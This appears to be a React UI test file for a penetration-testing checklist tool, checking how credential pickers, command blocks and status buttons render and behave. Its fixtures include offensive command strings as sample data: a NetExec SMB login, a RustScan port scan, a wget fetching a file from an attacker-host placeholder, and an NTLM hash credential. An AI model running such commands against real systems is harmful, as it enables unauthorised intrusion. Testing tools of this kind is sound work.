import { readFileSync } from "node:fs";
import { render, screen } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { describe, expect, it, vi } from "vitest";
import { CommandList } from "../features/checklist/CommandList/CommandList";
import { CredentialPicker } from "../features/checklist/CredentialPicker/CredentialPicker";
import { GoalRow } from "../features/checklist/GoalRow/GoalRow";
import type { Credential } from "../types/credentials";
import { commandText } from "../features/commands/filledCommand";

// jsdom has no layout: these check the classes that decide wrapping (U5–U7).
const cred: Credential = {
  id: "c1", engagementId: "e1", type: "hash", username: "ted_admin", domain: "EXAM2.TEST", secret: "aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0",
  hashType: "ntlm", scope: "domain", localHostId: null, sourceHostId: null, source: null, notes: null, crackStatus: null, crackedFrom: null,
  fromSecretId: null, createdAt: 1, updatedAt: 1,
};

describe("layout (U5–U7)", () => {
  it("U5: the Commands use label sits on its own line above a full-width picker that ellipsizes with a title", () => {
    render(<CredentialPicker credentials={[cred]} value={cred} onChange={() => {}} />);
    const label = screen.getByText("Commands use:");
    const picker = screen.getByRole("combobox", { name: "Commands use" });
    expect(label.parentElement).toBe(picker.parentElement);
    expect(label.parentElement).toHaveClass("credential-picker");
    expect(picker).toHaveClass("credential-picker__select");
    const scss = readFileSync("src/features/checklist/CredentialPicker/CredentialPicker.scss", "utf8");
    expect(scss).toMatch(/\.credential-picker \{\s*display: grid;/);
    expect(scss).toMatch(/\.credential-picker__select \{\s*width: 100%;/);
    expect(picker.getAttribute("title")).toContain("ted_admin");
    expect(picker.querySelector(".select-trigger__value")).not.toBeNull();
  });

  it("U6: a command block wraps at whitespace, keeps each word whole, and its text stays selectable and copyable as written", () => {
    render(<CommandList commands={[commandText({ id: "a", title: "Run it", text: "nxc smb 10.10.67.140 -u tom" })]} />);
    const pre = screen.getByText((_, el) => el?.tagName === "PRE");
    // Wraps at whitespace (pre-wrap, no word breaking) and never scrolls sideways: the wrapping variant.
    expect(pre).toHaveClass("command-block__text", "command-block__text--wrap");
    expect(pre).not.toHaveClass("command-block__text--scroll");
    expect(pre.textContent).toBe("nxc smb 10.10.67.140 -u tom");
  });

  it("Copy is an icon button in the fixed right track of the CommandBlock; the description is full width above", () => {
    render(<CommandList commands={[commandText({ id: "a", title: "A long description of what this command does on the target", text: "id" })]} />);
    const copy = screen.getByRole("button", { name: /Copy command: A long description/ });
    const block = screen.getByTestId("command-block");
    expect(block).toContainElement(copy);
    // A fixed 28px track for Copy, 8px from the text: the text never runs under it.
    const row = copy.parentElement!;
    expect(row).toHaveClass("command-block__box");
    expect(copy.className).not.toMatch(/absolute/);
    expect(copy.querySelector("svg")).not.toBeNull();
    const desc = screen.getByText(/A long description/);
    expect(block).not.toContainElement(desc);
    expect(desc.className).not.toMatch(/truncate/);
  });
  it("status is one 28px button with an 18px icon per status, named for the step and what a click does (§2.2)", () => {
    const cases = [
      { status: "todo", name: "Status: Scan it: to do. Mark done", icon: "Circle" },
      { status: "done", name: "Status: Scan it: done. Mark to do", icon: "CheckCircle" },
      { status: "na", name: "Status: Scan it: N/A. Mark to do", icon: "MinusCircle" },
    ] as const;
    for (const c of cases) {
      const { unmount } = render(
        <ul>
          <GoalRow goal={{ id: "g", title: "Scan it", why: "Because." }} state={{ status: c.status }} commands={[]} evidence={[]} onStatus={vi.fn()} onNotes={vi.fn()} />
        </ul>,
      );
      const btn = screen.getByRole("button", { name: c.name });
      expect(btn).toHaveClass("icon-button", "goal-row__status");
      expect(btn).toHaveAttribute("data-status", c.status);
      expect(btn.querySelector("svg")).toHaveAttribute("width", "18");
      expect(screen.queryByRole("radiogroup")).not.toBeInTheDocument();
      unmount();
    }
    const scss = readFileSync("src/features/checklist/GoalRow/GoalRow.scss", "utf8");
    expect(scss).toMatch(/\.goal-row \{[^}]*grid-template-columns: 28px 28px minmax\(0, 1fr\);[^}]*column-gap: var\(--space-xs\);[^}]*row-gap: var\(--space-md\);/);
    expect(scss).toMatch(/\.goal-row__status \{\s*color: var\(--muted\);/);
    expect(scss).toMatch(/&\[data-status="done"\] \{\s*color: var\(--accent\);/);
    expect(scss).toMatch(/&\[data-status="na"\] \{\s*color: var\(--faint\);/);
    expect(scss).toMatch(/\.goal-row__body \{[^}]*gap: var\(--space-md\);/);
  });

  it("click toggles To do and Done; ⌥-click sets N/A; any click on N/A makes it To do", async () => {
    const onStatus = vi.fn();
    const mount = (status: "todo" | "done" | "na") =>
      render(
        <ul>
          <GoalRow goal={{ id: "g", title: "Scan it" }} state={{ status }} commands={[]} evidence={[]} onStatus={onStatus} onNotes={vi.fn()} />
        </ul>,
      );
    const user = userEvent.setup();
    const cases: [status: "todo" | "done" | "na", alt: boolean, to: string][] = [
      ["todo", false, "done"], ["done", false, "todo"], ["na", false, "todo"],
      ["todo", true, "na"], ["done", true, "na"], ["na", true, "todo"],
    ];
    for (const [status, alt, to] of cases) {
      onStatus.mockClear();
      const { unmount } = mount(status);
      const btn = screen.getByRole("button", { name: /^Status: Scan it: / });
      if (alt) {
        await user.keyboard("{Alt>}");
        await user.click(btn);
        await user.keyboard("{/Alt}");
      } else await user.click(btn);
      expect(onStatus, `${status} alt=${alt}`).toHaveBeenCalledExactlyOnceWith("g", to);
      unmount();
    }
  });

  it("Space and ⌥-Space do what a click and an ⌥-click do", async () => {
    const onStatus = vi.fn();
    render(
      <ul>
        <GoalRow goal={{ id: "g", title: "Scan it" }} state={{ status: "todo" }} commands={[]} evidence={[]} onStatus={onStatus} onNotes={vi.fn()} />
      </ul>,
    );
    const user = userEvent.setup();
    screen.getByRole("button", { name: /^Status: Scan it: / }).focus();
    await user.keyboard(" ");
    expect(onStatus).toHaveBeenCalledExactlyOnceWith("g", "done");
    onStatus.mockClear();
    await user.keyboard("{Alt>} {/Alt}");
    expect(onStatus).toHaveBeenCalledExactlyOnceWith("g", "na");
  });

  it("the status tooltip is the artboard's line: the status, then what a click and an ⌥-click do", async () => {
    const tips = {
      todo: "To do · click to mark done, ⌥-click for N/A",
      done: "Done · click to mark to do, ⌥-click for N/A",
      na: "N/A · click or ⌥-click to mark to do",
    } as const;
    for (const [status, tip] of Object.entries(tips) as [keyof typeof tips, string][]) {
      const { unmount } = render(
        <ul>
          <GoalRow goal={{ id: "g", title: "Scan it" }} state={{ status }} commands={[]} evidence={[]} onStatus={vi.fn()} onNotes={vi.fn()} />
        </ul>,
      );
      await userEvent.setup().hover(screen.getByRole("button", { name: /^Status: Scan it: / }));
      expect((await screen.findAllByText(tip)).length, status).toBeGreaterThan(0);
      unmount();
    }
  });

  it("a command wraps only at spaces: each word is a nowrap token, the text and copy unchanged", () => {
    render(<CommandList commands={[commandText({ id: "a", title: "Scan", text: "rustscan -a 10.10.20.15 -- -sC -sV" })]} />);
    const block = screen.getByTestId("command-block");
    const words = [...block.querySelectorAll("[data-token]")];
    expect(words.map((w) => w.textContent)).toEqual(["rustscan", "-a", "10.10.20.15", "--", "-sC", "-sV"]);
    for (const w of words) expect(w).toHaveClass("command-block__token");
    expect(block.querySelector("pre")).toHaveClass("command-block__text--wrap");
    expect(block.querySelector("pre")!.textContent).toBe("rustscan -a 10.10.20.15 -- -sC -sV");
  });

  it("unresolved tokens stay marked inside their word, even with a placeholder in the middle", () => {
    render(<CommandList commands={[{ ...commandText({ id: "a", title: "Get", text: "wget http://{LHOST}:80/x", unresolved: ["LHOST"] }), tokens: ["{LHOST}"] }]} />);
    const mark = screen.getByText("{LHOST}");
    expect(mark.tagName).toBe("MARK");
    expect(mark.closest("[data-token]")!.textContent).toBe("http://{LHOST}:80/x");
  });

  it("a DC picked by name is flagged on the command", () => {
    render(<CommandList commands={[{ ...commandText({ id: "a", title: "Sync", text: "ntpdate 10.0.0.10" }), dcByName: true }]} />);
    expect(screen.getByText("DC (by name)")).toBeInTheDocument();
  });
});
